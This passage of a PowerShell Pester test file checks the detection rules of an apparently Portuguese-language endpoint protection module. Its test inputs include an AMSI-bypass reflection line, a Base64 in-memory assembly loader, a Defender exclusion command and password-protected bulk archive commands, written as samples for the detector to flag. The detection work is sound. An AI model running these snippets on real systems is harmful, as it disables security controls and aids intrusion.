                foreach ($x in @(@(50, 'C:\Dados\x.exe', $n, $n), @(51, 'C:\Dados\bom.exe', $n, $n), @(52, 'C:\Dados\copia.exe', 1000, $n), @(53, 'C:\WinThor\PCSIS1.exe', $n, $n))) { [pscustomobject]@{ ProcessId = $x[0]; Name = $x[1].Split('\')[-1]; ExecutablePath = $x[1]; CommandLine = ''; ReadTransferCount = [long]$x[2]; WriteTransferCount = [long]$x[3]; CreationDate = 'a' } } }
            foreach ($i in 1..4) {
                foreach ($k in 1..12) { Add-MDFolderChange -Evento 'Changed', "D:\Dep\p$k\a.docx", '', '1' -Estado $e }
                Add-MDFolderChange -Evento 'Changed', 'C:\Users\a\AppData\Local\x.txt', '', '1' -Estado $e; $e.PastasMudadas.Count | Should -Be 12
                Invoke-MDRewriteMinute -Policy $pol -Estado $e
                if ($i -eq 2) { Should -Invoke Suspend-MDProcess -Times 0 }
            }
            Should -Invoke Suspend-MDProcess -ParameterFilter { $ProcessId -eq 50 }; Should -Invoke Suspend-MDProcess -Times 0 -ParameterFilter { $ProcessId -ne 50 }
            $e = New-MDRuleState; foreach ($i in 1..4) { Add-MDFolderChange -Evento 'Changed', 'D:\Dep\a.docx', '', '1' -Estado $e; Invoke-MDRewriteMinute -Policy $pol -Estado $e }; $e.Regrava.Count | Should -Be 0
        }
    }
    It '85: acha começo embaralhado, meio embaralhado e arquivo renomeado; edição normal não' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $r = Join-Path $env:MAISDETECT_HOME 'docs'; $rnd = New-Object Random 7
            foreach ($i in 1..30) { [void][IO.Directory]::CreateDirectory("$r/p$i"); [IO.File]::WriteAllText("$r/p$i/nota.txt", ("linha de texto comum $i`n" * 2000)) }
            Mock Get-MDTopWriterProcess { }
            Invoke-MDSampleMinute -Policy $pol -Estado $e -Raiz $r; $e.Amostra.Itens.Count | Should -Be 30
            $volta = { $e.Amostra.Prox = [datetime]::MinValue; Invoke-MDSampleMinute -Policy $pol -Estado $e -Raiz $r }
            foreach ($i in 10..20) { [IO.File]::WriteAllText("$r/p$i/nota.txt", ("texto editado $i`n" * 3000)) }; & $volta; Should -Invoke Write-MDAlert -Times 0
            $b = New-Object byte[] 40000; $rnd.NextBytes($b); [IO.File]::WriteAllBytes("$r/p1/nota.txt", $b)
            $t = [IO.File]::ReadAllBytes("$r/p2/nota.txt"); [Array]::Copy($b, 0, $t, 12000, 25000); [IO.File]::WriteAllBytes("$r/p2/nota.txt", $t); & $volta; Should -Invoke Write-MDAlert -Times 0
            $e = New-MDRuleState; Remove-Item (Join-Path (Get-MDRegistroFolder) 'amostra.json') -Force
            foreach ($i in 1, 2) { [IO.File]::WriteAllText("$r/p$i/nota.txt", ("linha`n" * 6000)) }; Invoke-MDSampleMinute -Policy $pol -Estado $e -Raiz $r
            [IO.File]::WriteAllBytes("$r/p1/nota.txt", $b); [IO.File]::WriteAllBytes("$r/p2/nota.txt", $t); Remove-Item "$r/p3/nota.txt"; [IO.File]::WriteAllBytes("$r/p3/nota.txt.akx", $b); & $volta
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 85 -and $Mensagem -match '^3 documentos' -and $Mensagem -match 'meio' }
            $e.Amostra.Itens.Count | Should -Be 27
            $e2 = New-MDRuleState; Invoke-MDSampleMinute -Policy $pol -Estado $e2 -Raiz $r; $e2.Amostra.Itens.Count | Should -Be 27
        }
    }
    It '86: reconhece a regra do Firewall e o filtro escondido que cortam o antivírus' {
        InModuleScope MaisDetect.Protect {
            Test-MDAvBlockRule 'v2.30|Action=Block|Active=TRUE|Dir=Out|App=C:\Program Files\McAfee\mcshield.exe|Name=x|' | Should -Be 'mcshield'
            Test-MDAvBlockRule 'v2.30|Action=Allow|Active=TRUE|Dir=Out|App=C:\Program Files\McAfee\mcshield.exe|Name=x|' | Should -Be ''
            Test-MDAvBlockRule 'v2.30|Action=Block|Active=FALSE|Dir=Out|App=C:\P\mcshield.exe|Name=x|' | Should -Be ''
            Test-MDAvBlockRule 'v2.30|Action=Block|Active=TRUE|Dir=Out|App=C:\P\jogo.exe|Name=x|' | Should -Be ''
            $hx = { param($t) -join ([Text.Encoding]::Unicode.GetBytes("$t`0") | ForEach-Object { $_.ToString('x2') }) }
            $f = { param($id, $prog, $ac) "<item><filterKey>{a}</filterKey><displayData><name>Custom</name></displayData><filterCondition><item><fieldKey>FWPM_CONDITION_ALE_APP_ID</fieldKey><conditionValue><byteBlob><data>$(& $hx $prog)</data></byteBlob></conditionValue></item></filterCondition><action><type>$ac</type></action><filterId>$id</filterId></item>" }
            $x = "<filters>$(& $f 11 '\device\harddiskvolume3\defender\msmpeng.exe' 'FWP_ACTION_BLOCK')$(& $f 12 '\device\harddiskvolume3\defender\msmpeng.exe' 'FWP_ACTION_PERMIT')$(& $f 13 '\device\harddiskvolume3\x\outro.exe' 'FWP_ACTION_BLOCK')</filters>"
            $l = @(Read-MDWfpBlock $x); $l.Count | Should -Be 1; $l[0].Id | Should -Be '11'; $l[0].Quem | Should -Be 'msmpeng'
        }
    }
    It '87: arquivo novo no domínio avisa; na pasta do Windows só se alguém entrou pela rede' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $dm = Join-Path $env:MAISDETECT_HOME 'sysvol'; $w = Join-Path $env:MAISDETECT_HOME 'win'; foreach ($p in $dm, $w) { [void][IO.Directory]::CreateDirectory($p) }
            [IO.File]::WriteAllText("$dm/entrada.bat", 'a'); Mock Find-MDLogonOrigin { $script:orig }; $script:orig = ''; Mock Write-MDRegistro { }
            Invoke-MDSharedRunMinute -Policy $pol -Estado $e -Dominio $dm -Windows $w; Should -Invoke Write-MDAlert -Times 0
            [IO.File]::WriteAllText("$dm/novo.exe", 'a'); [IO.File]::WriteAllText("$dm/leia.txt", 'a'); [IO.File]::WriteAllText("$w/a.exe", 'a')
            Invoke-MDSharedRunMinute -Policy $pol -Estado $e -Dominio $dm -Windows $w; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'novo\.exe' }; Should -Invoke Write-MDAlert -Times 1 -Exactly
            $script:orig = '10.1.1.9'; [IO.File]::WriteAllText("$w/b.exe", 'a'); [IO.File]::WriteAllText("$w/bom.exe", 'a'); Invoke-MDSharedRunMinute -Policy $pol -Estado $e -Dominio $dm -Windows $w
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'b\.exe' -and $Origem -eq '10.1.1.9' }; Should -Invoke Write-MDAlert -Times 2 -Exactly
        }
    }
    It '88: compactar com senha avisa depois de aprender, sem mostrar a senha' {
        InModuleScope MaisDetect.Protect {
            foreach ($l in '7z.exe a -pSegredo -mhe=on d.7z D:\Dados', '"C:\Program Files\WinRAR\rar.exe" a -hpSegredo -r x.rar D:\Dados', 'zip -r -P Segredo d.zip pasta') { Get-MDArchivePassword -Nome ($l.Trim('"').Split('\')[-1].Split(' ')[0].Trim('"')) -Linha $l | Should -Not -Be '' -Because $l }
            foreach ($l in '7z.exe x -pSegredo d.7z', '7z.exe a d.7z D:\Dados', 'rar.exe a -r x.rar D:\Dados', 'notepad.exe a -p.txt') { Get-MDArchivePassword -Nome $l.Split(' ')[0] -Linha $l | Should -Be '' -Because $l }
            $pol = Import-MDPolicy; $e = New-MDRuleState; $p = [pscustomobject]@{ Nome = '7z.exe'; Linha = '7z.exe a -pSegredo rotina.7z D:\Dados'; Usuario = 'X\a' }
            Invoke-MDArchiveProcess -Processo $p -Policy $pol -Estado $e | Should -Be ''
            $b = Read-MDBase 'compactado'; foreach ($k in @($b.Keys)) { if ($k -like '#inicio*') { $b.Remove($k) } }; $b["#inicio|$((Get-Date).AddDays(-8).ToString('yyyy-MM-dd'))"] = $true; Save-MDBase 'compactado' $b
            Invoke-MDArchiveProcess -Processo $p -Policy $pol -Estado $e | Should -Be ''
            $p.Linha = '7z.exe a -pSegredo roubo.7z E:\Tudo'; Invoke-MDArchiveProcess -Processo $p -Policy $pol -Estado $e | Should -Be 'Avisou'
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -notmatch 'Segredo' -and $Mensagem -match 'roubo' }
        }
    }
    It '89 e 92: três máquinas virtuais, e três serviços de atualização que estavam ligados' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Get-MDVmStop { foreach ($n in $script:vm) { [pscustomobject]@{ Nome = $n; Quando = (Get-Date) } } }
            $script:vm = 'A', 'B', 'B'; Invoke-MDVmMinute -Policy $pol -Estado $e; Should -Invoke Write-MDAlert -Times 0; $script:vm = 'A', 'B', 'C'; Invoke-MDVmMinute -Policy $pol -Estado $e; Should -Invoke Write-MDAlert -Times 1 -Exactly
            $script:st = @{ wuauserv = 3; UsoSvc = 2; BITS = 3; DoSvc = 4 }; Mock Get-MDUpdateStart { $script:st.Clone() }; Mock Set-MDRegistryValue { $script:st[$Path.Split('\')[-1]] = $Value }; if (-not (Get-Command sc.exe -ErrorAction SilentlyContinue)) { function global:sc.exe { } }
            Invoke-MDUpdateServiceMinute -Policy $pol -Estado $e; $script:st.wuauserv = 4; $script:st.UsoSvc = 4; Invoke-MDUpdateServiceMinute -Policy $pol -Estado $e; Should -Invoke Write-MDAlert -Times 1 -Exactly
            $script:st.BITS = 4; Invoke-MDUpdateServiceMinute -Policy $pol -Estado $e; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 92 -and $Acao -eq 'Religou' }
            $script:st.UsoSvc | Should -Be 2; $script:st.DoSvc | Should -Be 4
        }
    }
    It '93 e 94: CPU firme com o mesmo endereço por uma hora, e placa de vídeo por 10 minutos' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Add-MDFamilyFile { }; Mock Get-MDFileMark { if ($Caminho -match 'mina') { @{ Marcas = 'a, b, c'; Quantas = 3; Assinatura = 'Invalida' } } else { @{ Marcas = ''; Quantas = 0; Assinatura = '' } } }
            $m = @{ Conteudo = @{}; Cpu = @{}; Destinos = @{}; Tabela = @() }
            foreach ($x in @(@(30, 'mina.exe'), @(31, 'sistema.exe'), @(32, 'oracle.exe'), @(33, 'troca.exe'), @(34, 'bom.exe'))) { $m.Tabela += [pscustomobject]@{ ProcessId = $x[0]; Name = $x[1]; ExecutablePath = "C:\App\$($x[1])" }; $m.Cpu[$x[0]] = @{ Pct = 60.0 }; $m.Destinos[$x[0]] = @('8.8.8.8:443') }
            foreach ($i in 1..61) { $m.Destinos[33] = @("9.9.9.$i`:443"); $m.Cpu[30].Pct = 58.0 + ($i % 4); [void](Invoke-MDSteadyMinute -Mineracao $m -Policy $pol -Estado $e) }
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 30 }; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'sistema\.exe' -and $Acao -eq 'Avisou' }; Should -Invoke Write-MDAlert -Times 2 -Exactly
            Mock Get-MDGpuUse { @{ 30 = 90.0; 34 = 90.0; 31 = 5.0 } }; Mock Set-MDResourceNote { }
            foreach ($i in 1..12) { [void](Invoke-MDGpuMinute -Mineracao $m -Policy $pol -Estado $e) }; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 94 }
            Mock Get-MDGpuUse { $null }; [void](Invoke-MDGpuMinute -Mineracao $m -Policy $pol -Estado $e); $e.SemGpu | Should -BeTrue
        }
    }
}

Describe 'Segunda leva: vírus e invasão (101 a 107)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect { Mock Write-MDAlert { }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'p' } }; Mock Get-MDRuleStage { 'Ativado' }; Mock Get-MDFileIdentity { 'sha:1' }; Mock Test-MDOwnEngine { $false }; Mock Test-MDWinthorFile { $false }; Mock Get-MDQuickSignature { if ($Caminho -match 'bom') { 'Valida' } else { 'Invalida' } } }
    }
    It '101: volta o programa anterior, só avisa no Winthor e respeita o Desfazer' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $p = Join-Path $env:MAISDETECT_HOME 'bin'; [void][IO.Directory]::CreateDirectory($p); foreach ($n in 'velho.exe', 'novo.exe', 'bom.exe') { [IO.File]::WriteAllText("$p/$n", $n) }
            $script:sv = @{ Coletor = "$p/velho.exe"; PCSIS = "$p/velho.exe"; Atual = "$p/velho.exe" }
            Mock Get-MDServiceImage { foreach ($n in @($script:sv.Keys)) { [pscustomobject]@{ Nome = $n; Valor = 'ImagePath'; Comando = $script:sv[$n]; Local = "HKLM:\x\$n" } } }; Mock Get-MDServiceFile { $Comando }; Mock New-ItemProperty { $script:sv[$LiteralPath.Split('\')[-1]] = $Value }
            $vai = { $e['ProxTrocaServico'] = $null; Invoke-MDServiceSwapMinute -Policy $pol -Estado $e }
            & $vai; & $vai; Should -Invoke Write-MDAlert -Times 0
            $script:sv.Coletor = "$p/novo.exe"; $script:sv.PCSIS = "$p/novo.exe"; $script:sv.Atual = "$p/bom.exe"; & $vai
            $script:sv.Coletor | Should -Be "$p/velho.exe"; $script:sv.PCSIS | Should -Be "$p/novo.exe"
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Acao -eq 'Desfez a troca' }; Should -Invoke Write-MDAlert -Times 2 -Exactly
            $a = @(Get-MDAction -Status Ativa); $a.Count | Should -Be 1; Undo-MDAction -Id $a[0].Id -Confirm:$false; $script:sv.Coletor | Should -Be "$p/novo.exe"
            $e.Avisos = @{}; & $vai; $script:sv.Coletor | Should -Be "$p/novo.exe"
        }
    }
    It '102: reconhece programa e script no registro; configuração grande não' {
        InModuleScope MaisDetect.Protect {
            $pe = New-Object byte[] 8000; $pe[0] = 0x4D; $pe[1] = 0x5A; $pe[60] = 128; $pe[128] = 0x50; $pe[129] = 0x45
            Test-MDRegistryCode $pe | Should -Match 'programa inteiro'; Test-MDRegistryCode ('TVqQAA' + ('A' * 5000)) | Should -Match 'Base64'; Test-MDRegistryCode ('4D5A' + ('90' * 5000)) | Should -Match 'hexa'
            $sc = '$b=[Convert]::' + 'FromBase' + '64String($x);' + 'I' + 'EX ([Text.Encoding]::UTF8.GetString($b));' + ('#' * 200); Test-MDRegistryCode $sc | Should -Match 'PowerShell'
            foreach ($n in ('{"a":1}' * 3000), 'curto', 12, (New-Object byte[] 9000), ('abc ' * 500)) { Test-MDRegistryCode $n | Should -Be '' }
            $i = @([pscustomobject]@{ Tipo = 'Tarefa'; Nome = 'x'; Comando = 'powershell -c "(gp HKCU:\Software\Abc).v"' })
            (Test-MDRegistryUsed -Local 'Registry::HKEY_USERS\S-1-5-21-1\SOFTWARE\Abc' -Itens $i).Nome | Should -Be 'x'; Test-MDRegistryUsed -Local 'HKLM:\SOFTWARE\Outro' -Itens $i | Should -BeNullOrEmpty
        }
    }
    It '103: DLL falsa ao lado de programa assinado em pasta aberta' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Get-MDFakeDll { 'D:\Baixado\version.dll' }; Mock Add-MDFamilyFile { }
            $p = { param($c) [pscustomobject]@{ Nome = $c.Split('\')[-1]; Caminho = $c; Usuario = 'a' } }
            Invoke-MDSideloadProcess -Processo (& $p 'D:\Baixado\bom.exe') -Policy $pol -Estado $e | Should -Be 'Avisou'
            Invoke-MDSideloadProcess -Processo (& $p 'D:\Baixado2\ruim.exe') -Policy $pol -Estado $e | Should -Be ''; Invoke-MDSideloadProcess -Processo (& $p 'C:\Program Files\App\bom.exe') -Policy $pol -Estado $e | Should -Be ''
        }
    }
    It '104: separa certeza de aviso, ignora o próprio Mais Detect e script comum' {
        InModuleScope MaisDetect.Protect {
            $am = 'am' + 'si'
            (Test-MDScriptBlock "[Ref].Assembly.GetType('x').GetField('${am}Init'+'Failed','NonPublic,Static').SetValue(`$null,`$true)").Certo | Should -BeTrue
            (Test-MDScriptBlock ('[Reflection.Assembly]::Load([Convert]::' + 'FromBase' + '64String($a))')).Certo | Should -BeTrue
            (Test-MDScriptBlock ('Add-Mp' + 'Preference -ExclusionPath C:\x')).Certo | Should -BeFalse
            foreach ($t in 'Get-ChildItem C:\ | Out-File a.txt', '[Reflection.Assembly]::LoadWithPartialName("System.Web")', 'Get-MpPreference', '(New-Object Net.WebClient).DownloadFile("a","b")') { Test-MDScriptBlock $t | Should -BeNullOrEmpty }
            $pol = Import-MDPolicy; $e = New-MDRuleState; $x = { param($t, $c) "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>4104</EventID><Execution ProcessID='777' ThreadID='1'/></System><EventData><Data Name='ScriptBlockText'>$([Security.SecurityElement]::Escape($t))</Data><Data Name='Path'>$c</Data></EventData></Event>" }
            $mal = '[Reflection.Assembly]::Load([Convert]::' + 'FromBase' + '64String($a))'
            Invoke-MDScriptBlockEvent -XmlTexto (& $x $mal '') -Policy $pol -Estado $e | Should -Be 'Pausou o programa'; Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 777 }
            Invoke-MDScriptBlockEvent -XmlTexto (& $x $mal 'C:\M\bom.psm1') -Policy $pol -Estado $e | Should -Be ''; Invoke-MDScriptBlockEvent -XmlTexto (& $x $mal 'C:\Baixado\MaisDetect.Protect.psm1') -Policy $pol -Estado $e | Out-Null
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly; Should -Invoke Write-MDAlert -Times 1 -Exactly
        }
    }
    It '104: lê o -enc e o .ps1 na abertura, porque o Windows não grava sozinho o carregador em Base64' {
        $d = Join-Path $TestDrive 'ps'; [void](New-Item -ItemType Directory $d -Force)
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $mal = '[Reflection.Assembly]::Load([Convert]::' + 'FromBase' + '64String($a))'
            [IO.File]::WriteAllText("$d/mau.ps1", $mal); [IO.File]::WriteAllText("$d/bom.ps1", 'Get-Date'); $script:lido = "$d/mau.ps1"; Mock Get-MDLineScript { , @($script:lido) }; Mock Get-MDQuickSignature { 'Invalida' }
            $p = { param($n, $l, $i) [pscustomobject]@{ Nome = $n; Caminho = 'C:\Windows\powershell.exe'; Linha = $l; Pid = $i; Usuario = 'X\y' } }
            Invoke-MDScriptCommand -Processo (& $p 'powershell.exe' 'powershell -File mau.ps1' 801) -Policy $pol -Estado $e | Should -Be 'Pausou o programa'
            Invoke-MDScriptCommand -Processo (& $p 'notepad.exe' 'notepad mau.ps1' 802) -Policy $pol -Estado $e | Should -Be ''
            $script:lido = "$d/bom.ps1"; Invoke-MDScriptCommand -Processo (& $p 'powershell.exe' 'powershell -File bom.ps1' 803) -Policy $pol -Estado $e | Should -Be ''
            $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($mal)); Invoke-MDScriptCommand -Processo (& $p 'powershell.exe' "powershell -enc $b" 804) -Policy $pol -Estado $e | Should -Be 'Pausou o programa'
            Mock Get-MDQuickSignature { 'Valida' }; $script:lido = "$d/mau.ps1"; Invoke-MDScriptCommand -Processo (& $p 'powershell.exe' 'powershell -File mau.ps1' 805) -Policy $pol -Estado $e | Should -Be ''
            Should -Invoke Suspend-MDProcess -Times 2 -Exactly
        }
    }
    It 'todo comando que o painel usa está liberado nos dois arquivos do módulo' {
        $m = Get-Module MaisDetect.Protect; $psd = Import-PowerShellDataFile (Join-Path $PSScriptRoot '../MaisDetect.Protect.psd1')
        foreach ($n in $psd.FunctionsToExport) { $m.ExportedFunctions.ContainsKey($n) | Should -BeTrue -Because $n }
    }
    It 'programa já pausado não é pausado de novo; se alguém religou, é' {
        InModuleScope MaisDetect.Protect {
            $h = [datetime]'2027-01-01'; $f = { param($r) [pscustomobject]@{ StartTime = $h; Threads = @([pscustomobject]@{ ThreadState = 'Wait'; WaitReason = 'Suspended' }, [pscustomobject]@{ ThreadState = 'Wait'; WaitReason = $r }) } }
            Mock Get-MDAction { [pscustomobject]@{ Tipo = 'ProcessoSuspenso'; Desfazer = [pscustomobject]@{ Pid = 55; InicioTicks = $h.Ticks } } }
            Test-MDAlreadyPaused 55 (& $f 'Suspended') | Should -BeTrue; Test-MDAlreadyPaused 55 (& $f 'UserRequest') | Should -BeFalse; Test-MDAlreadyPaused 56 (& $f 'Suspended') | Should -BeFalse
        }
    }
    It '46: o caminho de 32 bits é o mesmo lugar, conta uma vez só' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDRegValue { if ($Chave -match 'sethc') { @{ Debugger = 'C:\x\cmd.exe' } } else { @{} } }
            @(Test-MDLoginScreen -Estado (New-MDRuleState) | Where-Object { $_ -and $_.Jeito -eq 'Debugger' }).Count | Should -Be 1
        }
    }
    It '105: avisa quando abre mais, desfaz só se veio de comando escondido' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $script:r = @{ Recusa = '1'; Uma = '1'; Porta = '3389'; Sombra = ''; SombraRdp = ''; Dll = 'c:\windows\system32\termsrv.dll' }; Mock Get-MDRemoteDesktopState { $script:r.Clone() }; Mock Restore-MDRemoteDesktop { $script:r[$Campo] = $Antes[$Campo]; [pscustomobject]@{ Id = 'd' } }
            $vai = { Invoke-MDRemoteDesktopMinute -Policy $pol -Estado $e }; & $vai; & $vai; Should -Invoke Write-MDAlert -Times 0
            $script:r.Recusa = '0'; & $vai; & $vai; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Acao -eq 'Avisou' }; $script:r.Recusa | Should -Be '0'
            $e['RemotoCmd'] = @{ Quando = (Get-Date); Usuario = 'x'; Linha = 'powershell -w hidden ...'; Oculto = $true }; $script:r.Porta = '4455'; & $vai; $script:r.Porta | Should -Be '3389'; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Acao -eq 'Desfez a troca' }
            $script:r.Recusa = '1'; & $vai; Should -Invoke Write-MDAlert -Times 2 -Exactly
            $e2 = New-MDRuleState; $script:r.Dll = 'c:\x\rdpwrap.dll'; Invoke-MDRemoteDesktopMinute -Policy $pol -Estado $e2; Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'rdpwrap' }
        }
    }
    It '106: conta nova de administrador: criada pelo site é desligada; pela equipe, só avisa' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Find-MDLogonOrigin { '' }; Mock Set-MDGuestEnabled { }; Mock Test-MDDomainController { $false }
            $x = { param($id, $h) "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>$id</EventID></System><EventData>$(foreach ($k in $h.Keys) { "<Data Name='$k'>$($h[$k])</Data>" })</EventData></Event>" }
            $cria = { param($sid, $q, $n) [void](Invoke-MDAccountEvent -XmlTexto (& $x 4720 @{ TargetSid = $sid; TargetUserName = 'novo'; SubjectUserSid = $q; SubjectDomainName = 'D'; SubjectUserName = $n; SubjectLogonId = '0x9' }) -Policy $pol -Estado $e); Invoke-MDAccountEvent -XmlTexto (& $x 4732 @{ TargetSid = 'S-1-5-32-544'; MemberSid = $sid }) -Policy $pol -Estado $e }
            & $cria 'S-1-5-21-1-1' 'S-1-5-82-1' 'DefaultAppPool' | Should -Be 'Desligou'; Should -Invoke Set-MDGuestEnabled -Times 1 -Exactly -ParameterFilter { $Sid -eq 'S-1-5-21-1-1' -and -not $Ligado }
            & $cria 'S-1-5-21-1-2' 'S-1-5-21-1-500' 'Administrador' | Should -Be 'Avisou'
            Invoke-MDAccountEvent -XmlTexto (& $x 4732 @{ TargetSid = 'S-1-5-32-544'; MemberSid = 'S-1-5-21-1-9' }) -Policy $pol -Estado $e | Should -Be ''
            [void](Invoke-MDAccountEvent -XmlTexto (& $x 4720 @{ TargetSid = 'S-1-5-21-1-3'; TargetUserName = 'c' }) -Policy $pol -Estado $e); Invoke-MDAccountEvent -XmlTexto (& $x 4732 @{ TargetSid = 'S-1-5-32-545'; MemberSid = 'S-1-5-21-1-3' }) -Policy $pol -Estado $e | Should -Be ''
        }
    }
    It '107: aprende 14 dias e depois avisa uma vez, menos na atualização do Winthor' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Add-MDFamilyFile { }; Mock Get-MDWinthorConfig { [pscustomobject]@{ Pastas = @(); De = 22; Ate = 23; Achadas = @() } }
            $r = { param($c, $h = 10) Invoke-MDFirstRunProcess -Processo ([pscustomobject]@{ Nome = $c.Split('\')[-1]; Caminho = $c; Linha = ''; Pai = ''; Usuario = 'a' }) -Policy $pol -Estado $e -Agora ([datetime]"2027-01-05 ${h}:30") }
            & $r 'D:\App\a.exe' | Should -Be ''; Save-MDFirstRun -Policy $pol -Estado $e; (Get-MDResourceNote)[107] | Should -Match '14 dias'
            $b = $e.ProgVistos; foreach ($k in @($b.Keys)) { if ($k -like '#inicio*') { $b.Remove($k) } }; $b["#inicio|$((Get-Date).AddDays(-15).ToString('yyyy-MM-dd'))"] = $true
            & $r 'D:\App\a.exe' | Should -Be ''; & $r 'D:\App\b.exe' | Should -Be 'Avisou'; & $r 'D:\App\b.exe' | Should -Be ''; & $r 'D:\App\bom.exe' | Should -Be ''; & $r 'C:\WinThor\PCSIS77.exe' 22 | Should -Be ''; & $r 'C:\WinThor\PCADM.exe' 10 | Should -Be 'Avisou'
        }
    }
}

Describe 'Segunda leva: recursos (114 a 117)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect { $script:MDVacinas = $null; Mock Write-MDAlert { }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'p' } }; Mock Get-MDRuleStage { 'Ativado' }; Mock Get-MDFileIdentity { 'sha:1' }; Mock Test-MDOwnEngine { $false }; Mock Get-MDQuickSignature { if ($Caminho -match 'bom') { 'Valida' } else { 'Invalida' } } }
    }
    It '114: pausa só família certa sem assinatura; assinado avisa; número reaproveitado é ignorado' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Get-MDFamilyWeight { if ($Regra -eq "certa") { 'Certo' } else { 'Duvida' } }
            $script:c = 'C:\x\ruim.exe'; $script:q = (Get-Date).AddHours(-1); Mock Get-CimInstance { [pscustomobject]@{ Name = 'a.exe'; ExecutablePath = $script:c; CreationDate = $script:q } }
            $v = { param($n) Invoke-MDMemoryResult -ProcessId 50 -Regras $n -Policy $pol -Estado $e }
            & $v 'certa' | Should -Be 'Pausou o programa'; Should -Invoke Suspend-MDProcess -Times 1 -Exactly
            $script:c = 'C:\x\bom.exe'; & $v 'certa' | Should -Be 'Avisou'; & $v 'outra' | Should -Be ''
            $script:c = 'C:\WinThor\PCSIS1.exe'; & $v 'certa' | Should -Be 'Avisou'
            $script:c = 'C:\x\r2.exe'; & $v 'outra' | Should -Be 'Avisou'; $script:c = 'C:\x\r4.exe'; Mock Get-MDFamilyWeight { 'Certo' }; & $v 'Windows_Ransomware_Ragnarok_1cab7ea1' | Should -Be 'Avisou'; $script:c = 'C:\x\r3.exe'; $script:q = (Get-Date).AddHours(1); & $v 'certa' | Should -Be ''
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
        }
    }
    It '114: roda uma vez por dia na hora escolhida, e fora dela só os suspeitos' {
        InModuleScope MaisDetect.Protect {
            Set-MDMemoryHour -Hora 4 -Usuario 't'; $pol = Import-MDPolicy; $e = New-MDRuleState; Get-MDMemoryHour $pol | Should -Be 4; { Set-MDMemoryHour -Hora 24 } | Should -Throw
            $d = Join-Path $env:MAISDETECT_HOME 'lim'; foreach ($a in 'bin/yara64.exe', 'bin/yarac64.exe', 'dados/yara/memoria.yar') { [void][IO.Directory]::CreateDirectory([IO.Path]::GetDirectoryName("$d/$a")); [IO.File]::WriteAllText("$d/$a", 'x') }
            $script:alvos = @(); Mock Get-MDMemoryTarget { $script:alvos += , @($So); 70 }; Mock Start-MDLeitura { @{ S = @{ Fim = $null; Grupos = @{}; Erro = ''; Lidos = 1; Parar = $false }; PS = [pscustomobject]@{} } }; Mock Join-Path { "$Path/$($ChildPath -replace '\\', '/')" }
            Invoke-MDMemoryMinute -Policy $pol -Estado $e -Pasta $d -Agora '2027-01-05 03:59'; Should -Invoke Start-MDLeitura -Times 0
            Invoke-MDMemoryMinute -Policy $pol -Estado $e -Pasta $d -Agora '2027-01-05 04:00'; Should -Invoke Start-MDLeitura -Times 1 -Exactly
            $e.MemExame.S.Fim = Get-Date; Invoke-MDMemoryMinute -Policy $pol -Estado $e -Pasta $d -Agora '2027-01-05 04:05'; Should -Invoke Start-MDLeitura -Times 1 -Exactly; $e.MemExame | Should -BeNullOrEmpty
            Add-MDMemoryTarget -Estado $e -ProcessId 70; Invoke-MDMemoryMinute -Policy $pol -Estado $e -Pasta $d -Agora '2027-01-05 10:00'; Should -Invoke Start-MDLeitura -Times 2 -Exactly; $script:alvos[-1] | Should -Be 70
            $e.MemFila.Count | Should -Be 0
        }
    }
    It '115: guarda o que veio da Central e retira só arquivo igual, sem assinatura e não liberado' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $d = Join-Path $env:MAISDETECT_HOME 'arq'; [void][IO.Directory]::CreateDirectory($d)
